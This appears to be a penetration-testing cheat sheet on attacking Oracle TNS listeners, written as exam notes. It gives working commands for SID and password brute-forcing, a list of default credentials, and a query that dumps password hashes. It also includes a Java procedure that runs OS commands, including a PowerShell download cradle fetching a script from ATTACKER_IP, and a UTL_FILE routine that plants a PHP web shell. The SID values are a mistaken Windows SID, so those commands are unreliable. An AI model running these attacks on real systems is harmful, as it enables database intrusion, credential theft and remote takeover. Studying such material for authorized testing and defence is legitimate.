# 12 — Oracle TNS Enumeration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 1521 (Oracle TNS Listener) is open.
>
> **FLOW:** SID GUESS → CREDS BRUTE → CONNECT (SQL*Plus/ODAT) → DUMP HASHES → RCE
>
> **PRIMARY CHECKS:** `odat`, `nmap oracle-sid-brute`, `sqlplus`, `sys.user$`
>
> **GOAL:** Identify valid SIDs, gain database access via default creds, extract password hashes, and execute OS commands via Java/External Tables.

---

## 🎯 OBJECTIVE

Interact with the Oracle Database by identifying the System Identifier (SID), authenticating with weak/default credentials, and leveraging powerful built-in packages (like `DBMS_SCHEDULER` or `Java`) to achieve Remote Code Execution (RCE) or file system access.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & SID Brute
nmap -p 1521 --script oracle-sid-brute,oracle-tns-version 172.16.5.25 -oA oracle_enum

# ODAT All-in-One Scan
./odat.py all -s 172.16.5.25 -p 1521
```

## Manual

### Version Banner Grab

```bash
nc -nv 172.16.5.25 1521
# Look for: Oracle TNS Listener 11.2.0.2.0
```

> [!CHECK]  
> **Look for:**
> - Valid SIDs (e.g., `XE`, `ORCL`, `PROD`).
> - Default credentials (`scott/tiger`, `system/manager`).
> - ODAT output showing "Valid credentials found".

---

# 🧭 02 — DECISION TREE

```text
                     ORACLE PORT OPEN
                          │
                          ▼
                 Enumerate SID?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Found SID       Try Common SIDs
              (nmap/odat)     (XE, ORCL)
                    │           │
                    ▼           ▼
              Brute Creds     Connect?
              (odat/scott)      │
                    │         FAIL
                    ▼           │
              Valid Creds     Move On
                    │           │
                   YES          │
                    │           │
                    ▼           ▼
              Connect (SQL*Plus) Enumerate DB
                    │           │
                    ▼           ▼
              Check Privs     Dump Hashes
              (SYSDBA?)       (sys.user$)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              RCE via Java    Crack Hashes
              or Scheduler    (Hashcat)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — SID & Credential Discovery

> [!WHEN]  
> You need to identify the database instance and valid login pairs.

### CHECK

```bash
# SID Brute Force
nmap -p 1521 --script oracle-sid-brute 172.16.5.25

# ODAT Password Guesser
./odat.py passwordguesser -s 172.16.5.25 -d S-1-5-21-3842939050-3880317879-2865463114
```

### EXPLOIT

Common defaults:
- `scott/tiger`
- `system/manager`
- `sys/sys`
- `dbsnmp/dbsnmp`

---

## Attack Vector 2 — Database Interaction & Hash Dumping

> [!WHEN]  
> You have valid credentials.

### CHECK

```bash
# Connect via SQL*Plus
sqlplus scott/tiger@172.16.5.25/S-1-5-21-3842939050-3880317879-2865463114

# Connect as SYSDBA (if privs allow)
sqlplus sys/password@172.16.5.25/S-1-5-21-3842939050-3880317879-2865463114 as sysdba
```

### EXPLOIT

```sql
-- List Users
SELECT username FROM dba_users;

-- Dump Password Hashes (Requires High Privs)
SELECT name, password FROM sys.user$;
```

### VERIFY

Copy hashes to local machine for cracking.

---

## Attack Vector 3 — Remote Code Execution (Java)

> [!WHEN]  
> You have high privileges (DBA/SYSDBA) and Java is enabled.

### EXPLOIT

```sql
-- Create Java Class for Command Execution
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "JAVACMD" AS
import java.io.*;
public class JAVACMD {
  public static void execCommand(String command) throws IOException {
    Runtime.getRuntime().exec(command);
  }
};
/

-- Create Procedure
CREATE OR REPLACE PROCEDURE JAVACMDPROC (p_command VARCHAR2) AS LANGUAGE JAVA NAME 'JAVACMD.execCommand(java.lang.String)';
/

-- Execute Command
EXEC JAVACMDPROC('whoami');
EXEC JAVACMDPROC('powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://ATTACKER_IP/shell.ps1'')"');
```

---

## Attack Vector 4 — File Read/Write (UTL_FILE / External Tables)

> [!WHEN]  
> Java is disabled, but you have directory privileges.

### EXPLOIT (ODAT)

```bash
# Upload File
./odat.py utlfile -s 172.16.5.25 -d S-1-5-21-3842939050-3880317879-2865463114 -U scott -P tiger --putFile /var/www/html shell.php ./shell.php

# Download File
./odat.py utlfile -s 172.16.5.25 -d S-1-5-21-3842939050-3880317879-2865463114 -U scott -P tiger --getFile /etc/passwd passwd.txt
```

### EXPLOIT (SQL)

```sql
-- Create Directory Object
CREATE DIRECTORY mydir AS '/var/www/html';

-- Write File
DECLARE
  f UTL_FILE.FILE_TYPE;
BEGIN
  f := UTL_FILE.FOPEN('MYDIR', 'shell.php', 'W');
  UTL_FILE.PUT_LINE(f, '<?php system($_GET["cmd"]); ?>');
  UTL_FILE.FCLOSE(f);
END;
/
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```sql
-- Verify RCE
EXEC JAVACMDPROC('id');

-- Verify File Upload
curl http://172.16.5.25/shell.php?cmd=id
```

> [!SUCCESS]  
> You have executed OS commands or accessed the file system.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove Java classes and directory objects if created.

```sql
DROP PROCEDURE JAVACMDPROC;
DROP JAVA SOURCE "JAVACMD";
DROP DIRECTORY mydir;
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
ORACLE ATTACKS
│
├── Enum SID (nmap/odat)
├── Brute Creds (scott/tiger)
├── Connect (sqlplus)
├── Dump Hashes (sys.user$)
├── RCE via Java (DBMS_JAVA)
└── File Access (UTL_FILE/ODAT)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|SID Brute|`nmap -p 1521 --script oracle-sid-brute 172.16.5.25`|
|All Enum|`./odat.py all -s 172.16.5.25`|
|Connect|`sqlplus user/pass@172.16.5.25/S-1-5-21-3842939050-3880317879-2865463114`|
|Dump Hashes|`SELECT name, password FROM sys.user$;`|
|Exec Cmd (Java)|`EXEC JAVACMDPROC('whoami');`|
|Upload File|`./odat.py utlfile ... --putFile ...`|
|Common Creds|`scott/tiger`, `system/manager`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|SID Brute|High volume TNS requests|Restrict listener access via tcp.validnode_checking|
|Default Creds|Login attempts|Change all default passwords immediately|
|Java RCE|Unexpected Java class creation|Disable Java in DB if not needed|
|Hash Dump|Access to sys.user$|Restrict SELECT ANY DICTIONARY privilege|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Oracle is complex but powerful.** The key is the SID. Once you have the SID and a credential pair, the database becomes a gateway to the OS via Java or External Tables. Always check for `scott/tiger`.

> [!TLDR]  
> **1. Find SID → 2. Get Creds → 3. Connect → 4. Dump Hashes → 5. RCE via Java.**

---

Next: **13_RDP**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

